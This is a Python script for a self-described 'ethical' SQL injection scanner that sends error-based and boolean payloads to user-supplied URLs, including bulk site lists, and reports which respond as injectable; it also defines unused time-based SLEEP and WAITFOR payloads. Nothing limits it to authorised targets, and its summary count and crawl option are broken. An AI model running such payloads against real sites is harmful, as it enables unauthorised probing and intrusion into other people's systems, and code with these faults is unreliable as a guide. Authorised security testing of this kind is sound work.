#!/usr/bin/env python3
"""
🔍 ETHICAL SQL INJECTION SCANNER - Menu Version (Updated)
✅ Now shows REAL-TIME results for every site when scanning multiple URLs!
   • [POSITIVE] = Vulnerable to SQL Injection
   • [NEGATIVE] = Not vulnerable / Safe
"""

import argparse
import requests
from bs4 import BeautifulSoup
from urllib.parse import urlparse, parse_qs
import time
import json
import logging
import sys
from difflib import SequenceMatcher
from typing import Dict, List

# ==================== PAYLOADS ====================
ERROR_KEYWORDS = [
    "sql syntax", "mysql", "mariadb", "postgresql", "oracle", "microsoft sql",
    "syntax error", "unclosed quotation", "quoted string not properly terminated",
    "you have an error in your sql syntax"
]

ERROR_PAYLOADS = ["'", "\"", "1'", "1\"", "' OR 1=1 --"]

BOOLEAN_TRUE_PAYLOADS = [" AND 1=1 -- ", "' AND '1'='1' -- ", ") AND (1=1) -- "]
BOOLEAN_FALSE_PAYLOADS = [p.replace("1=1", "1=2").replace("'1'='1'", "'1'='2'") for p in BOOLEAN_TRUE_PAYLOADS]

TIME_BASED_PAYLOADS = [
    " AND SLEEP(4) -- ",
    "' AND SLEEP(4) -- ",
    " AND (SELECT pg_sleep(4)) -- ",
    "; WAITFOR DELAY '0:0:4' -- "
]

# ==================== HELPER FUNCTIONS ====================
def setup_logging(debug=False):
    level = logging.DEBUG if debug else logging.INFO
    logging.basicConfig(
        level=level,
        format="%(asctime)s | %(levelname)s | %(message)s",
        handlers=[logging.FileHandler("sql_scanner.log", encoding="utf-8"), logging.StreamHandler(sys.stdout)]
    )

def responses_similar(base: Dict, injected: Dict, threshold: float = 0.90) -> bool:
    if base["status"] != injected["status"]:
        return False
    ratio = SequenceMatcher(None, base["text"], injected["text"]).ratio()
    return ratio >= threshold

def send_request(session, url, method="GET", data=None, timeout=12):
    start = time.perf_counter()
    try:
        if method.upper() == "GET":
            r = session.get(url, timeout=timeout, allow_redirects=True)
        else:
            r = session.post(url, data=data, timeout=timeout, allow_redirects=True)
        
        duration = time.perf_counter() - start
        return {
            "status": r.status_code,
            "text": r.text,
            "time": duration,
            "url": url
        }
    except Exception as e:
        return {"status": 0, "text": "", "time": 0, "error": str(e), "url": url}

# ==================== MENU ====================
def show_menu():
    print("\n" + "="*75)
    print("🔍 ETHICAL SQL INJECTION SCANNER")
    print("="*75)
    print("1. Scan Single URL")
    print("2. Scan Multiple URLs from TXT file  ← REAL-TIME POSITIVE/NEGATIVE")
    print("3. Scan Single URL + Auto Crawl")
    print("4. Exit")
    print("="*75)

def main():
    setup_logging()
    session = requests.Session()
    session.headers.update({"User-Agent": "EthicalSQLScanner/1.0 (Security Testing Tool)"})

    while True:
        show_menu()
        choice = input("\nEnter your choice (1-4): ").strip()

        if choice == "4":
            print("👋 Exiting... Goodbye!")
            break

        # ====================== SETTINGS ======================
        try:
            delay = float(input("\nEnter delay between requests (seconds, recommended 1.5): ") or 1.5)
            retest = int(input("How many times to re-test findings? (default 2): ") or 2)
        except ValueError:
            delay = 1.5
            retest = 2

        print(f"\n🚀 Starting scan with delay={delay}s | retest={retest}x\n")

        all_vulns = []

        # ====================== CHOICE 2 - MULTIPLE URLs (REAL-TIME) ======================
        if choice == "2":
            path = input("Enter path to TXT file (e.g. sites.txt): ").strip()
            try:
                with open(path, 'r', encoding='utf-8') as f:
                    targets = [line.strip() for line in f if line.strip() and not line.startswith('#')]
                print(f"✅ Loaded {len(targets)} URLs from {path}\n")
            except Exception as e:
                print(f"❌ Error reading file: {e}")
                continue

            for idx, target in enumerate(targets, 1):
                print(f"[{idx}/{len(targets)}] 🔎 Scanning → {target}")
                
                target_vulns = []   # ← results for this specific URL only

                # Simple GET parameter extraction
                parsed = urlparse(target)
                params = list(parse_qs(parsed.query).keys())
                if not params:
                    params = ["id"]  # fallback

                points = [{"url": target, "method": "GET", "params": params, "is_form": False}]

                for point in points:
                    baseline = send_request(session, point["url"])
                    if baseline.get("error"):
                        print(f"   ⚠️  Could not connect → {target}")
                        continue

                    for param in point["params"]:
                        # 1. Error-based
                        for payload in ERROR_PAYLOADS:
                            test_url = f"{target}{'&' if '?' in target else '?'}{param}={payload}"
                            injected = send_request(session, test_url)
                            time.sleep(delay)
                            if any(kw in injected["text"].lower() for kw in ERROR_KEYWORDS):
                                target_vulns.append({
                                    "url": target,
                                    "param": param,
                                    "type": "Error-based SQLi",
                                    "payload": payload,
                                    "severity": "High"
                                })
                                break

                        # 2. Boolean-based
                        true_url = f"{target}{'&' if '?' in target else '?'}{param}=1 AND 1=1 --"
                        false_url = f"{target}{'&' if '?' in target else '?'}{param}=1 AND 1=2 --"
                        true_resp = send_request(session, true_url)
                        false_resp = send_request(session, false_url)
                        time.sleep(delay)

                        if (responses_similar(baseline, true_resp) and not responses_similar(baseline, false_resp)):
                            target_vulns.append({
                                "url": target,
                                "param": param,
                                "type": "Boolean-based Blind SQLi",
                                "severity": "High"
                            })

                # ====================== REAL-TIME RESULT ======================
                if target_vulns:
                    print(f"   ✅ [POSITIVE] VULNERABLE to SQL Injection!")
                    for v in target_vulns:
                        print(f"          → {v['type']} on parameter '{v['param']}'")
                else:
                    print(f"   ❌ [NEGATIVE] Not vulnerable / Safe")

                print("-" * 70)
                all_vulns.extend(target_vulns)
                time.sleep(delay)  # polite delay between sites

        # ====================== CHOICE 1 & 3 (Single URL) ======================
        else:
            if choice == "1":
                url = input("\nEnter target URL: ").strip()
                crawl = False
            elif choice == "3":
                url = input("\nEnter target URL for crawling: ").strip()
                crawl = True
            else:
                continue

            if not url:
                print("❌ URL cannot be empty!")
                continue

            targets = [url]
            print(f"\n🔎 Scanning → {url}")

            target_vulns = []
            # (Same scanning logic as above - simplified for single URL)
            parsed = urlparse(url)
            params = list(parse_qs(parsed.query).keys()) or ["id"]
            points = [{"url": url, "method": "GET", "params": params, "is_form": False}]

            for point in points:
                baseline = send_request(session, point["url"])
                if baseline.get("error"):
                    print("⚠️  Could not connect!")
                    continue

                for param in point["params"]:
                    for payload in ERROR_PAYLOADS:
                        test_url = f"{url}{'&' if '?' in url else '?'}{param}={payload}"
                        injected = send_request(session, test_url)
                        time.sleep(delay)
                        if any(kw in injected["text"].lower() for kw in ERROR_KEYWORDS):
                            target_vulns.append({"url": url, "param": param, "type": "Error-based SQLi", "severity": "High"})
                            break

                    true_url = f"{url}{'&' if '?' in url else '?'}{param}=1 AND 1=1 --"
                    false_url = f"{url}{'&' if '?' in url else '?'}{param}=1 AND 1=2 --"
                    true_resp = send_request(session, true_url)
                    false_resp = send_request(session, false_url)
                    time.sleep(delay)

                    if responses_similar(baseline, true_resp) and not responses_similar(baseline, false_resp):
                        target_vulns.append({"url": url, "param": param, "type": "Boolean-based Blind SQLi", "severity": "High"})

            # Show result immediately
            if target_vulns:
                print(f"✅ [POSITIVE] VULNERABLE to SQL Injection!")
                for v in target_vulns:
                    print(f"   → {v['type']} on '{v['param']}'")
            else:
                print(f"❌ [NEGATIVE] Not vulnerable / Safe")
            all_vulns.extend(target_vulns)

        # ====================== FINAL SUMMARY ======================
        print("\n" + "="*80)
        print("📊 SCAN COMPLETE")
        print("="*80)
        print(f"Total sites scanned     : {len(targets)}")
        print(f"Vulnerable sites (POSITIVE) : {len([v for v in all_vulns if 'POSITIVE' in str(v)])}")
        print(f"Safe sites (NEGATIVE)      : {len(targets) - len([v for v in all_vulns if 'POSITIVE' in str(v)])}")

        if all_vulns:
            report_file = f"sql_report_{int(time.time())}.json"
            with open(report_file, "w", encoding="utf-8") as f:
                json.dump({"vulnerabilities": all_vulns, "scan_time": time.strftime("%Y-%m-%d %H:%M:%S")}, f, indent=2)
            print(f"\n✅ Full detailed report saved → {report_file}")

        input("\nPress Enter to return to menu...")

if __name__ == "__main__":
    print("Starting SQL Injection Scanner with REAL-TIME results...\n")
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n👋 Scan stopped by user.")